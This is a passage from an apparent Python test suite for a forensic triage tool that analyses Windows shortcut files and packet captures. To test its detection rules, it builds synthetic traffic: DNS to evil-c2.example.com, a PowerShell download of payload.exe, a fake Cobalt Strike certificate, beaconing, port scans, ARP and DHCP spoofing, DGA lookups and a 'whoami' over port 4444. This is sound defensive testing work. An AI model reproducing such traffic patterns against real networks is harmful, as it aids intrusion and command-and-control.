        struct.pack_into("<I", hdr, 0x14, flags)
        struct.pack_into("<I", hdr, 0x18, 0x20)
        ft = int((datetime.datetime(2026, 1, 2, 3, 4, 5, tzinfo=datetime.timezone.utc).timestamp() + 11644473600) * 1e7)
        struct.pack_into("<QQQ", hdr, 0x1C, ft, ft, ft)
        struct.pack_into("<IIIH", hdr, 0x34, 12345, 0, 1, 0)

        def enc(s):
            b = s.encode("utf-16-le" if unicode else "latin-1")
            return struct.pack("<H", len(s)) + b

        lbp = target.encode("latin-1") + b"\x00"
        li = struct.pack("<IIIIIII", 0x1C + len(lbp), 0x1C, 0x1, 0, 0x1C, 0, 0) + lbp
        body = bytearray(li)
        body += enc(name) + enc(target) + enc(workdir) + enc(args) + enc(r"%SystemRoot%\System32\shell32.dll")
        tdb = bytearray(0x60)
        struct.pack_into("<II", tdb, 0, 0x60, 0xA0000003)
        struct.pack_into("<II", tdb, 8, 0x58, 0)
        mid = machine.encode("latin-1")[:15] + b"\x00"
        tdb[16:16 + len(mid)] = mid
        body += tdb + b"\x00\x00\x00\x00"
        return bytes(hdr) + bytes(body)

    def test_fields(self):
        d = dork.analyze_lnk(self.make_lnk())
        self.assertEqual(d["local_base_path"], r"C:\Windows\System32\cmd.exe")
        self.assertIn("powershell", d["arguments"])
        self.assertEqual(d["working_dir"], r"C:\Windows\System32")
        self.assertEqual(d["machine_id"], "DESKTOP-ABC123")
        self.assertEqual(d["created"], "2026-01-02 03:04:05 UTC")
        self.assertEqual(d["target_size"], 12345)
        self.assertEqual(d["show_command"], "SW_SHOWNORMAL")
        self.assertIn("IsUnicode", d["link_flags"])
        self.assertEqual(len(d["sha256"]), 64)

    def test_suspicious_flag(self):
        d = dork.analyze_lnk(self.make_lnk())
        self.assertEqual(d["flags"][0]["level"], "high")
        self.assertIn("powershell", d["flags"][0]["message"])

    def test_clean(self):
        d = dork.analyze_lnk(self.make_lnk(target=r"C:\Windows\notepad.exe", args="", workdir=r"C:\Windows", machine="PC1"))
        self.assertEqual(d["flags"], [])

    def test_ansi(self):
        d = dork.analyze_lnk(self.make_lnk(unicode=False, args="", target=r"C:\tools\x.exe", workdir="", machine="M"))
        self.assertEqual(d["local_base_path"], r"C:\tools\x.exe")

    def test_not_lnk(self):
        self.assertIn("error", dork.analyze_lnk(b"this is not a shortcut, just some text here!"))
        self.assertIn("error", dork.analyze_lnk(b""))

    def test_route_post(self):
        import json as _json
        st, ct, body, _ = dork.web_route_post("/api/lnk", self.make_lnk())
        self.assertEqual(st, 200)
        data = _json.loads(body)
        self.assertEqual(data["machine_id"], "DESKTOP-ABC123")
        self.assertTrue(any(f["level"] == "high" for f in data["flags"]))

    def test_route_post_empty(self):
        import json as _json
        st, ct, body, _ = dork.web_route_post("/api/lnk", b"")
        self.assertEqual(st, 400)
        self.assertIn("error", _json.loads(body))


class TestPcap(unittest.TestCase):
    @staticmethod
    def _eth_ipv4(src, dst, proto, l4):
        import struct, socket
        eth = bytes.fromhex("aabbccddeeff112233445566") + struct.pack(">H", 0x0800)
        ip = struct.pack(">BBHHHBBH", 0x45, 0, 20 + len(l4), 1, 0, 64, proto, 0) + socket.inet_aton(src) + socket.inet_aton(dst)
        return eth + ip + l4

    @staticmethod
    def _udp(sp, dp, pl):
        import struct
        return struct.pack(">HHHH", sp, dp, 8 + len(pl), 0) + pl

    @staticmethod
    def _tcp(sp, dp, pl):
        import struct
        return struct.pack(">HHIIBBHHH", sp, dp, 0, 0, 0x50, 0x18, 1024, 0, 0) + pl

    @staticmethod
    def _dns(name):
        import struct
        q = b"".join(bytes([len(l)]) + l.encode() for l in name.split(".")) + b"\x00"
        return struct.pack(">HHHHHH", 0x1234, 0x0100, 1, 0, 0, 0) + q + struct.pack(">HH", 1, 1)

    @classmethod
    def make_pcap(cls):
        import struct
        pkts = [
            cls._eth_ipv4("192.168.1.10", "8.8.8.8", 17, cls._udp(50000, 53, cls._dns("evil-c2.example.com"))),
            cls._eth_ipv4("192.168.1.10", "93.184.216.34", 6,
                          cls._tcp(50001, 80, b"GET /x.bin HTTP/1.1\r\nHost: downloads.evil.net\r\n\r\n")),
            cls._eth_ipv4("192.168.1.10", "10.0.0.5", 6, cls._tcp(50002, 445, b"\x00\x00")),
        ]
        hdr = b"\xd4\xc3\xb2\xa1" + struct.pack("<HHiIII", 2, 4, 0, 0, 65535, 1)
        body = b"".join(struct.pack("<IIII", 1700000000 + i, 0, len(p), len(p)) + p for i, p in enumerate(pkts))
        return hdr + body

    def test_counts_and_protocols(self):
        d = dork.analyze_pcap(self.make_pcap())
        self.assertEqual(d["format"], "pcap")
        self.assertEqual(d["packets"], 3)
        protos = {p["proto"]: p["count"] for p in d["protocols"]}
        self.assertEqual(protos.get("TCP"), 2)
        self.assertEqual(protos.get("UDP"), 1)

    def test_dns_and_http(self):
        d = dork.analyze_pcap(self.make_pcap())
        self.assertIn("evil-c2.example.com", [q["value"] for q in d["dns_queries"]])
        self.assertIn("downloads.evil.net", [h["value"] for h in d["http_hosts"]])

    def test_ports_and_talkers(self):
        d = dork.analyze_pcap(self.make_pcap())
        ports = [p["value"] for p in d["server_ports"]]
        self.assertTrue(any("53 (DNS)" in p for p in ports))
        self.assertTrue(any("445 (SMB)" in p for p in ports))
        self.assertEqual(d["top_talkers"][0]["value"], "192.168.1.10")

    def test_http_flag(self):
        d = dork.analyze_pcap(self.make_pcap())
        self.assertTrue(any("Plaintext HTTP" in f["message"] for f in d["flags"]))

    def test_pcapng(self):
        import struct

        def blk(btype, body):
            total = (12 + len(body) + 3) & ~3
            pad = total - 12 - len(body)
            return struct.pack("<II", btype, total) + body + b"\x00" * pad + struct.pack("<I", total)

        shb = blk(0x0A0D0D0A, struct.pack("<IHHq", 0x1A2B3C4D, 1, 0, -1))
        idb = blk(0x00000001, struct.pack("<HHI", 1, 0, 65535))
        pkt = self._eth_ipv4("10.0.0.2", "1.1.1.1", 17,
                             self._udp(40000, 53, self._dns("tunnel.very-long-subdomain-for-exfil-testing-abcdefgh.example.com")))
        epb = blk(0x00000006, struct.pack("<IIIII", 0, 0, 0, len(pkt), len(pkt)) + pkt)
        d = dork.analyze_pcap(shb + idb + epb)
        self.assertEqual(d["format"], "pcapng")
        self.assertEqual(d["packets"], 1)
        self.assertTrue(any("tunneling" in f["message"] for f in d["flags"]))

    def test_not_pcap(self):
        self.assertIn("error", dork.analyze_pcap(b"PK\x03\x04 not a capture file"))
        self.assertIn("error", dork.analyze_pcap(b""))

    def test_route_post(self):
        import json as _json
        st, ct, body, _ = dork.web_route_post("/api/pcap", self.make_pcap())
        self.assertEqual(st, 200)
        data = _json.loads(body)
        self.assertEqual(data["packets"], 3)

    def test_route_post_empty(self):
        import json as _json
        st, ct, body, _ = dork.web_route_post("/api/pcap", b"")
        self.assertEqual(st, 400)
        self.assertIn("error", _json.loads(body))


class TestPcapDeep(unittest.TestCase):
    """The capture reader as NetworkMiner/Zeek-style triage: known JA3/JA4 vectors and one synthetic capture per rule."""
    T = 1767225600.0                      # 2026-01-01 00:00:00 UTC
    MAC_A, MAC_R, MAC_X = bytes.fromhex("020000000001"), bytes.fromhex("0200000000fe"), bytes.fromhex("0200000000aa")
    # the ClientHello from the JA4 specification's example (Chrome), with GREASE values and a shuffled extension order
    JA4_CIPHERS = [0x0A0A, 0x1301, 0x1302, 0x1303, 0xC02B, 0xC02F, 0xC02C, 0xC030, 0xCCA9, 0xCCA8, 0xC013, 0xC014, 0x009C,
                   0x009D, 0x002F, 0x0035]
    JA4_SIGS = [0x0403, 0x0804, 0x0401, 0x0503, 0x0805, 0x0501, 0x0806, 0x0601]

    @staticmethod
    def hello(ciphers, exts, version=0x0303):
        import struct
        body = struct.pack(">H", version) + b"\x11" * 32 + b"\x00" + struct.pack(">H", 2 * len(ciphers))
        body += b"".join(struct.pack(">H", c) for c in ciphers) + b"\x01\x00"
        ext = b"".join(struct.pack(">HH", t, len(d)) + d for t, d in exts)
        body += struct.pack(">H", len(ext)) + ext
        hs = b"\x01" + len(body).to_bytes(3, "big") + body
        return b"\x16\x03\x01" + struct.pack(">H", len(hs)) + hs

    @staticmethod
    def sni(name):
        import struct
        e = b"\x00" + struct.pack(">H", len(name)) + name.encode()
        return struct.pack(">H", len(e)) + e

    @staticmethod
    def u16list(vals, prefix=2):
        import struct
        b = b"".join(struct.pack(">H", v) for v in vals)
        return (struct.pack(">H", len(b)) if prefix == 2 else bytes([len(b)])) + b

    @classmethod
    def ja4_hello(cls, host="example.com"):
        alpn = b"".join(bytes([len(p)]) + p for p in (b"h2", b"http/1.1"))
        exts = [(0x1A1A, b""), (0x0000, cls.sni(host)), (0x0017, b""), (0xFF01, b"\x00"),
                (0x000A, cls.u16list([0x2A2A, 0x001D, 0x0017, 0x0018])), (0x000B, b"\x01\x00"), (0x0023, b""),
                (0x0010, len(alpn).to_bytes(2, "big") + alpn), (0x0005, b"\x01\x00\x00\x00\x00"),
                (0x000D, cls.u16list(cls.JA4_SIGS)), (0x0012, b""), (0x0033, b"\x00\x00"), (0x002D, b"\x01\x01"),
                (0x002B, cls.u16list([0x3A3A, 0x0304, 0x0303], 1)), (0x001B, b"\x02\x00\x02"), (0x4469, b"\x00\x03\x02h2"),
                (0x0015, b"\x00" * 10)]
        return cls.hello(cls.JA4_CIPHERS, exts)

    def test_ja3_and_ja4_known_vectors(self):
        import struct
        # JA3: the example in the Salesforce README
        h = self.hello([47, 53, 5, 10, 49161, 49162, 49171, 49172, 50, 56, 19, 4],
                       [(0, self.sni("example.com")), (10, self.u16list([23, 24, 25])), (11, b"\x01\x00")], version=0x0301)
        ch = dork._pcap_client_hello(dork._pcap_tls_msgs(h)[0][1])
        self.assertEqual(ch["ja3"], "769,47-53-5-10-49161-49162-49171-49172-50-56-19-4,0-10-11,23-24-25,0")
        self.assertEqual(ch["ja3_hash"], "ada70206e40642a3e4461f35503241d5")
        # JA4: the example in FoxIO's technical details (t13d1516h2_8daaf6152771_e5627efa2ab1)
        ch = dork._pcap_client_hello(dork._pcap_tls_msgs(self.ja4_hello())[0][1])
        self.assertEqual(ch["ja4"], "t13d1516h2_8daaf6152771_e5627efa2ab1")
        self.assertEqual((ch["sni"], ch["alpn"], ch["offered"]), ("example.com", ["h2", "http/1.1"], 0x0304))
        self.assertTrue(ch["ja3"].startswith("771,4865-4866-4867-49195-"))                 # GREASE left out, order kept
        self.assertIn(",0-23-65281-10-11-35-16-5-13-18-51-45-43-27-17513-21,29-23-24,0", ch["ja3"])
        # ALPN with non-alphanumeric bytes: the first and last hex digits; no SNI: "i"; no ALPN: "00"
        alp = lambda v: (0x0010, struct.pack(">H", len(v) + 1) + bytes([len(v)]) + v)
        self.assertEqual(dork._pcap_client_hello(dork._pcap_tls_msgs(self.hello([0x1301], [alp(b"\xab\xcd")]))[0][1])["ja4"][:10], "t12i0101ad")
        self.assertEqual(dork._pcap_client_hello(dork._pcap_tls_msgs(self.hello([0x1301], [alp(b"0\xab\xcd1")]))[0][1])["ja4"][:10], "t12i010101")
        self.assertEqual(dork._pcap_client_hello(dork._pcap_tls_msgs(self.hello([0x1301], []))[0][1])["ja4"], "t12i010000_" +
                         hashlib.sha256(b"1301").hexdigest()[:12] + "_000000000000")

    def test_real_client_hello(self):
        """A ClientHello made by this Python's own TLS library reads back with its SNI and ALPN."""
        import ssl
        ctx = ssl.create_default_context()
        ctx.set_alpn_protocols(["h2", "http/1.1"])
        inc, outg = ssl.MemoryBIO(), ssl.MemoryBIO()
        obj = ctx.wrap_bio(inc, outg, server_hostname="www.example.org")
        try:
            obj.do_handshake()
        except ssl.SSLWantReadError:
            pass
        msgs = dork._pcap_tls_msgs(outg.read())
        self.assertEqual(msgs[0][0], 1)
        ch = dork._pcap_client_hello(msgs[0][1])
        self.assertEqual((ch["sni"], ch["alpn"]), ("www.example.org", ["h2", "http/1.1"]))
        self.assertRegex(ch["ja4"], r"^t1[23]d[0-9]{4}h2_[0-9a-f]{12}_[0-9a-f]{12}$")
        self.assertRegex(ch["ja3_hash"], r"^[0-9a-f]{32}$")

    # ── a synthetic capture with one example of every rule ──
    @classmethod
    def eth(cls, payload, ethertype=0x0800, src=None, vlan=None):
        import struct
        tag = b"" if vlan is None else struct.pack(">HH", 0x8100, vlan)
        return cls.MAC_R + (src or cls.MAC_A) + tag + struct.pack(">H", ethertype) + payload

    @staticmethod
    def ip4(src, dst, proto, l4, ttl=64):
        import struct, socket
        return struct.pack(">BBHHHBBH", 0x45, 0, 20 + len(l4), 1, 0, ttl, proto, 0) + socket.inet_aton(src) + socket.inet_aton(dst) + l4

    @staticmethod
    def tcp(sp, dp, seq, ack, flags, pl=b""):
        import struct
        return struct.pack(">HHIIBBHHH", sp, dp, seq & 0xFFFFFFFF, ack & 0xFFFFFFFF, 0x50, flags, 65535, 0, 0) + pl

    @staticmethod
    def udp(sp, dp, pl):
        import struct
        return struct.pack(">HHHH", sp, dp, 8 + len(pl), 0) + pl

    @staticmethod
    def dnsmsg(name, qtype=1, resp=False, rcode=0, answers=()):
        import struct, socket
        q = b"".join(bytes([len(l)]) + l.encode() for l in name.split(".")) + b"\x00" + struct.pack(">HH", qtype, 1)
        flags = (0x8180 | rcode) if resp else 0x0100
        out = struct.pack(">HHHHHH", 0x4242, flags, 1, len(answers), 0, 0) + q
        for ip in answers:
            out += b"\xc0\x0c" + struct.pack(">HHIH", 1, 1, 300, 4) + socket.inet_aton(ip)
        return out

    @staticmethod
    def dhcp(op, mac, mtype, yiaddr="0.0.0.0", opts=b""):
        import socket
        return (bytes([op, 1, 6, 0]) + b"\x12\x34\x56\x78" + b"\x00" * 8 + socket.inet_aton(yiaddr) + b"\x00" * 8 + mac + b"\x00" * 10
                + b"\x00" * 192 + b"\x63\x82\x53\x63" + bytes([53, 1, mtype]) + opts + b"\xff")

    @staticmethod
    def arp(op, mac, ip, tip):
        import struct, socket
        return struct.pack(">HHBBH", 1, 0x0800, 6, 4, op) + mac + socket.inet_aton(ip) + b"\x00" * 6 + socket.inet_aton(tip)

    @staticmethod
    def pcap(recs, linktype=1):
        import struct
        hdr = struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 262144, linktype)
        return hdr + b"".join(struct.pack("<IIII", int(t), int(round((t % 1) * 1e6)), len(f), len(f)) + f for t, f in recs)

    PE = None

    @classmethod
    def make_capture(cls):
        import gzip, ipaddress, struct, socket
        T, recs = cls.T, []
        at = lambda dt, frame: recs.append((T + dt, frame))
        A, R, X = cls.MAC_A, cls.MAC_R, cls.MAC_X
        e4 = lambda s, d, p, l4, ttl=64, src=None, vlan=None: cls.eth(cls.ip4(s, d, p, l4, ttl), src=src, vlan=vlan)
        C = "192.168.1.10"
        # DNS on VLAN 100: update.example.net -> 5.6.7.8; an IPv6 query behind a hop-by-hop header
        at(0, e4(C, "192.168.1.1", 17, cls.udp(53001, 53, cls.dnsmsg("update.example.net")), 128, vlan=100))
        at(0.01, e4("192.168.1.1", C, 17, cls.udp(53, 53001, cls.dnsmsg("update.example.net", resp=True, answers=["5.6.7.8"])), 64, src=R))
        q6 = cls.udp(53002, 53, cls.dnsmsg("v6.example.org", 28))
        ip6 = struct.pack(">IHBB", 0x60000000, 8 + len(q6), 0, 64) + ipaddress.IPv6Address("2001:db8::10").packed + \
            ipaddress.IPv6Address("2001:db8::53").packed + bytes([17, 0]) + b"\x01\x04\x00\x00\x00\x00" + q6
        at(0.02, cls.eth(ip6, 0x86DD))
        # TLS 1.2 to 5.6.7.8: the ClientHello in two segments that arrive out of order; ServerHello + a Cobalt Strike certificate
        ch = cls.ja4_hello("update.example.net")
        at(1.0, e4(C, "5.6.7.8", 6, cls.tcp(50010, 443, 1000, 0, 0x02), 128))
        at(1.05, e4("5.6.7.8", C, 6, cls.tcp(443, 50010, 5000, 1001, 0x12), 50, src=R))
        at(1.06, e4(C, "5.6.7.8", 6, cls.tcp(50010, 443, 1001, 5001, 0x10), 128))
        at(1.07, e4(C, "5.6.7.8", 6, cls.tcp(50010, 443, 1001 + 100, 5001, 0x18, ch[100:]), 128))
        at(1.08, e4(C, "5.6.7.8", 6, cls.tcp(50010, 443, 1001, 5001, 0x18, ch[:100]), 128))
        sh = struct.pack(">H", 0x0303) + b"\x22" * 32 + b"\x00" + struct.pack(">H", 0xC02F) + b"\x00"
        ex = struct.pack(">HH", 0xFF01, 1) + b"\x00" + struct.pack(">HH", 0x0010, 5) + b"\x00\x03\x02h2"
        sh += struct.pack(">H", len(ex)) + ex
        cert = fake_cert(cn="Major Cobalt Strike", o="cyberstrike")
        cb = (len(cert) + 3).to_bytes(3, "big") + len(cert).to_bytes(3, "big") + cert
        hs = b"\x02" + len(sh).to_bytes(3, "big") + sh + b"\x0b" + len(cb).to_bytes(3, "big") + cb
        at(1.12, e4("5.6.7.8", C, 6, cls.tcp(443, 50010, 5001, 1001 + len(ch), 0x18, b"\x16\x03\x03" + struct.pack(">H", len(hs)) + hs), 50, src=R))
        # plain HTTP: PowerShell fetches a program (gzip + chunked, in three segments), then a HEAD on the same connection
        pe = bytearray(512)
        pe[0:2], pe[60:64], pe[128:132], pe[150:152], pe[200:216] = b"MZ", (128).to_bytes(4, "little"), b"PE\0\0", b"\x02\x01", b"This is a test!!"
        cls.PE = pe = bytes(pe)
        gz = gzip.compress(pe)
        body = b"%x\r\n" % 50 + gz[:50] + b"\r\n" + b"%x\r\n" % (len(gz) - 50) + gz[50:] + b"\r\n0\r\n\r\n"
        ua = "Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.19041.1"
        req = ("GET /payload.exe HTTP/1.1\r\nHost: 5.6.7.9\r\nUser-Agent: %s\r\nAccept: */*\r\n\r\n"
               "HEAD /check HTTP/1.1\r\nHost: 5.6.7.9\r\nUser-Agent: %s\r\n\r\n" % (ua, ua)).encode()
        resp = (b"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Encoding: gzip\r\nTransfer-Encoding: chunked\r\n\r\n"
                + body + b"HTTP/1.1 200 OK\r\nContent-Length: 1234\r\n\r\n")
        at(2.0, e4(C, "5.6.7.9", 6, cls.tcp(50020, 80, 7000, 0, 0x02), 128))
        at(2.01, e4("5.6.7.9", C, 6, cls.tcp(80, 50020, 9000, 7001, 0x12), 50, src=R))
        at(2.02, e4(C, "5.6.7.9", 6, cls.tcp(50020, 80, 7001, 9001, 0x18, req), 128))
        for k, (a, b) in enumerate(((0, 60), (60, 120), (120, len(resp)))):
            at(2.1 + k / 100, e4("5.6.7.9", C, 6, cls.tcp(80, 50020, 9001 + a, 7001 + len(req), 0x18, resp[a:b]), 50, src=R))
        at(2.2, e4("5.6.7.9", C, 6, cls.tcp(80, 50020, 9001 + len(resp), 7001 + len(req), 0x11), 50, src=R))
        # a beacon: eight connections to 5.6.7.10:8443 about once a minute
        for i, j in enumerate((0, 0.3, -0.2, 0.1, 0, -0.3, 0.2, 0)):
            t = 100 + 60 * i + j
            at(t, e4(C, "5.6.7.10", 6, cls.tcp(51000 + i, 8443, 100 * i, 0, 0x02), 128))
            at(t + 0.05, e4("5.6.7.10", C, 6, cls.tcp(8443, 51000 + i, 777, 100 * i + 1, 0x12), 50, src=R))
        # a port scan of 192.168.1.20 (only 22 answers), then twelve Xmas packets
        for p in range(1, 41):
            at(600 + p / 100, e4("192.168.1.66", "192.168.1.20", 6, cls.tcp(40000, p, 1, 0, 0x02), src=X))
            at(600.005 + p / 100, e4("192.168.1.20", "192.168.1.66", 6, cls.tcp(p, 40000, 50, 2, 0x12 if p == 22 else 0x14), src=X))
        for k in range(12):
            at(601 + k / 100, e4("192.168.1.66", "192.168.1.20", 6, cls.tcp(40001, 80 + k, 9, 0, 0x29), src=X))
        # SSH banners
        at(700, e4(C, "192.168.1.20", 6, cls.tcp(50030, 22, 300, 0, 0x02), 128))
        at(700.01, e4("192.168.1.20", C, 6, cls.tcp(22, 50030, 800, 301, 0x12)))
        at(700.02, e4("192.168.1.20", C, 6, cls.tcp(22, 50030, 801, 301, 0x18, b"SSH-2.0-OpenSSH_9.6\r\n")))
        at(700.03, e4(C, "192.168.1.20", 6, cls.tcp(50030, 22, 301, 822, 0x18, b"SSH-2.0-PuTTY_Release_0.80\r\n"), 128))
        # ARP: two different MACs answer for the router's address
        at(800, cls.eth(cls.arp(2, R, "192.168.1.1", C), 0x0806, src=R))
        at(801, cls.eth(cls.arp(2, X, "192.168.1.1", C), 0x0806, src=X))
        # DHCP: a Windows laptop asks, a rogue server and the real one offer
        at(900, e4("0.0.0.0", "255.255.255.255", 17, cls.udp(68, 67, cls.dhcp(1, A, 1, opts=bytes([12, 8]) + b"LAPTOP-7" + bytes([60, 8]) + b"MSFT 5.0"))))
        at(900.1, e4("192.168.1.250", "255.255.255.255", 17, cls.udp(67, 68, cls.dhcp(2, A, 2, "192.168.1.99", bytes([54, 4]) + socket.inet_aton("192.168.1.250"))), src=X))
        at(900.2, e4("192.168.1.1", "255.255.255.255", 17, cls.udp(67, 68, cls.dhcp(2, A, 2, C, bytes([54, 4]) + socket.inet_aton("192.168.1.1"))), src=R))
        # thirty failed lookups (a DGA pattern) and a session on port 4444
        for k in range(30):
            at(1000 + k, e4("192.168.1.1", C, 17, cls.udp(53, 54000 + k, cls.dnsmsg("qx7k2m9z%d.biz" % k, resp=True, rcode=3)), src=R))
        at(1100, e4(C, "5.6.7.11", 6, cls.tcp(50040, 4444, 10, 0, 0x02), 128))
        at(1100.1, e4("5.6.7.11", C, 6, cls.tcp(4444, 50040, 20, 11, 0x12), 50, src=R))
        at(1100.2, e4(C, "5.6.7.11", 6, cls.tcp(50040, 4444, 11, 21, 0x18, b"whoami\n"), 128))
        at(1100.3, e4("5.6.7.11", C, 6, cls.tcp(4444, 50040, 21, 18, 0x18, b"user\n"), 50, src=R))
        return cls.pcap(recs) + struct.pack("<IIII", int(T + 1200), 0, 100, 100) + b"\x00" * 10      # the last packet is cut short

    def test_capture_rules_and_tables(self):
        import struct
        d = dork.analyze_pcap(self.make_capture())
        json.dumps(d)
        self.assertEqual(d["format"], "pcap")
        self.assertEqual((d["start"], d["end"], d["duration"]), ("2026-01-01 00:00:00.000Z", "2026-01-01 00:18:20.300Z", 1100.3))
        self.assertTrue(any("ends in the middle of a packet" in w for w in d["warnings"]))
        self.assertFalse(any("Parse stopped" in w or "unsupported" in w for w in d["warnings"]))
        f = {x["title"]: x for x in d["findings"]}
        self.assertEqual(sorted((x["level"], x["title"]) for x in d["findings"]), sorted([
            ("high", "A program was downloaded over plain HTTP"), ("high", "Default certificate: CN=Major Cobalt Strike"),
            ("medium", "Downloads by Windows command-line tools (PowerShell, certutil, BITS)"),
            ("medium", "Self-signed certificate on a public server"),
            ("medium", "Many failed lookups from one machine (DGA malware pattern)"),
            ("medium", "One IP address answered from several MAC addresses (ARP spoofing?)"),
            ("medium", "More than one DHCP server answered"), ("medium", "Port scanning"),
            ("medium", "Stealth-scan packets (NULL, FIN or Xmas TCP flags)"), ("medium", "Regular call-backs (beaconing)"),
            ("medium", "Traffic on notable port 4444 (Metasploit)"),
            ("low", "HTTP requests to a bare IP address"), ("low", "Plaintext HTTP traffic seen")]))
        self.assertEqual([x["level"] for x in d["findings"]], sorted((x["level"] for x in d["findings"]), key=["high", "medium", "low"].index))
        sha = hashlib.sha256(self.PE).hexdigest()
        prog = f["A program was downloaded over plain HTTP"]
        self.assertIn("http://5.6.7.9/payload.exe: Windows program (PE), 512 bytes, SHA-256 " + sha, prog["evidence"])
        self.assertEqual(prog["url"], "https://www.virustotal.com/gui/file/" + sha)
        self.assertIn("192.168.1.10 got NXDOMAIN for 30 different names", f["Many failed lookups from one machine (DGA malware pattern)"]["evidence"])
        self.assertEqual(f["One IP address answered from several MAC addresses (ARP spoofing?)"]["evidence"],
                         "192.168.1.1 ← 02:00:00:00:00:aa, 02:00:00:00:00:fe")
        self.assertEqual(f["More than one DHCP server answered"]["evidence"], "192.168.1.1, 192.168.1.250")
        self.assertIn("192.168.1.66 tried 40 ports on one host (192.168.1.20), 1 answered", f["Port scanning"]["evidence"])
        self.assertIn("192.168.1.66 → 192.168.1.20: 12 packets", f["Stealth-scan packets (NULL, FIN or Xmas TCP flags)"]["evidence"])
        self.assertIn("192.168.1.10 → 5.6.7.10:8443 every 59.9 s (±0.7%), 8 connections", f["Regular call-backs (beaconing)"]["evidence"])
        self.assertIn("e.g. 192.168.1.10 → 5.6.7.11:4444", f["Traffic on notable port 4444 (Metasploit)"]["evidence"])
        for x in d["findings"]: self.assertTrue(x["fix"] and x["evidence"])
        s = {x["id"]: x for x in d["sections"]}
        self.assertEqual(sorted(s), ["banners", "beacons", "dhcp", "dns", "files", "fingerprints", "flows", "hosts", "http", "scans", "tls"])
        ja3 = ("771,4865-4866-4867-49195-49199-49196-49200-52393-52392-49171-49172-156-157-47-53,"
               "0-23-65281-10-11-35-16-5-13-18-51-45-43-27-17513-21,29-23-24,0")
        self.assertEqual(s["tls"]["rows"], [["2026-01-01 00:00:01Z", "192.168.1.10", "5.6.7.8", "update.example.net", "TLS 1.2",
                                             "ECDHE-RSA-AES128-GCM-SHA256", "h2", "t13d1516h2_8daaf6152771_e5627efa2ab1",
                                             hashlib.md5(ja3.encode()).hexdigest(), hashlib.md5(b"771,49199,65281-16").hexdigest(),
                                             "Major Cobalt Strike (by Major Cobalt Strike), self-signed"]])
        self.assertEqual(s["fingerprints"]["rows"], [["t13d1516h2_8daaf6152771_e5627efa2ab1", hashlib.md5(ja3.encode()).hexdigest(), 1,
                                                      "192.168.1.10", "update.example.net"]])
        self.assertEqual(s["http"]["rows"], [
            ["2026-01-01 00:00:02Z", "192.168.1.10", "5.6.7.9", "GET", "http://5.6.7.9/payload.exe", "200", "application/octet-stream", 512,
             "Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.19041.1"],
            ["2026-01-01 00:00:02Z", "192.168.1.10", "5.6.7.9", "HEAD", "http://5.6.7.9/check", "200", "", 0,
             "Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.19041.1"]])
        self.assertEqual(s["files"]["rows"], [["2026-01-01 00:00:02Z", "192.168.1.10", "http://5.6.7.9/payload.exe", "Windows program (PE)",
                                               512, sha, "yes"]])
        self.assertEqual(s["banners"]["rows"], [["192.168.1.20", 22, "server", "SSH-2.0-OpenSSH_9.6"],
                                                ["192.168.1.20", 22, "client", "SSH-2.0-PuTTY_Release_0.80"]])
        self.assertEqual(s["dhcp"]["rows"], [["02:00:00:00:00:01", "LAPTOP-7", "MSFT 5.0", "192.168.1.10", "192.168.1.1", 3]])
        self.assertEqual(s["beacons"]["rows"], [["192.168.1.10", "5.6.7.10", 8443, "", 8, 59.9, 0.7, "2026-01-01 00:01:40Z",
                                                 "2026-01-01 00:08:40Z"]])
        self.assertEqual(s["scans"]["rows"], [["192.168.1.66", "192.168.1.20", "ports on one host", 40, 1]])
        dns = {r[0]: r for r in s["dns"]["rows"]}
        self.assertEqual(dns["update.example.net"], ["update.example.net", "A", "5.6.7.8", "NOERROR", 1, "192.168.1.10"])
        self.assertEqual(dns["v6.example.org"], ["v6.example.org", "AAAA", "", "no answer captured", 1, "2001:db8::10"])
        self.assertEqual(dns["qx7k2m9z3.biz"][3], "NXDOMAIN")
        hosts = {r[0]: r for r in s["hosts"]["rows"]}
        self.assertEqual(hosts["192.168.1.10"][1:4], ["02:00:00:00:00:01", "LAPTOP-7", "128: Windows"])
        self.assertEqual(hosts["5.6.7.8"][1:4], ["", "update.example.net", "64: Linux, macOS, Android, iOS"])
        self.assertEqual(hosts["192.168.1.20"][4], "22")
        self.assertEqual(hosts["5.6.7.9"][4], "80")
        flows = {(r[0], r[1], r[2]) for r in s["flows"]["rows"]}
        self.assertIn(("192.168.1.10", "5.6.7.8", "TCP/443 HTTPS"), flows)
        self.assertIn(("192.168.1.66", "192.168.1.20", "TCP/22 SSH"), flows)
        self.assertEqual(d["counts"], {"hosts": 13, "flows": 99, "dns": 32, "tls": 1, "http": 2, "files": 1, "beacons": 1, "scans": 1})
        self.assertIn("5.6.7.9", [h["value"] for h in d["http_hosts"]])
        self.assertIn("update.example.net", [q["value"] for q in d["dns_queries"]])
        # the command line prints every table and exits 2 on a high finding
        with tempfile.TemporaryDirectory() as tmp:
            pp = os.path.join(tmp, "cap.pcap")
            with open(pp, "wb") as fh: fh.write(self.make_capture())
            r = subprocess.run([sys.executable, SCRIPT, "--pcap", pp], env=ENV, stdout=subprocess.PIPE, stdin=subprocess.DEVNULL, timeout=60)
        out = r.stdout.decode("utf-8", "replace")
        self.assertEqual(r.returncode, 2)
        for part in ("Findings (13):", "Default certificate: CN=Major Cobalt Strike", "TLS handshakes (1):", "t13d1516h2_8daaf6152771_e5627efa2ab1",
                     "Files downloaded over HTTP (1):", sha, "Fix: Look the SHA-256 up", "https://www.virustotal.com/gui/file/" + sha,
                     "DNS lookups (32):", "… and 7 more", "Connections (99):"):
            self.assertIn(part, out)

    def test_quiet_capture_has_no_findings(self):
        """Ordinary traffic: one HTTPS session with TLS 1.3 and a DNS lookup, nothing flagged."""
        import struct
        C, recs, T = "192.168.1.10", [], self.T
        e4 = lambda s, d, p, l4, ttl=64: self.eth(self.ip4(s, d, p, l4, ttl))
        recs.append((T, e4(C, "192.168.1.1", 17, self.udp(53001, 53, self.dnsmsg("www.example.org")))))
        recs.append((T + 0.01, e4("192.168.1.1", C, 17, self.udp(53, 53001, self.dnsmsg("www.example.org", resp=True, answers=["93.184.215.14"])))))
        ch = self.ja4_hello("www.example.org")
        sh = struct.pack(">H", 0x0303) + b"\x22" * 32 + b"\x00" + struct.pack(">H", 0x1301) + b"\x00"
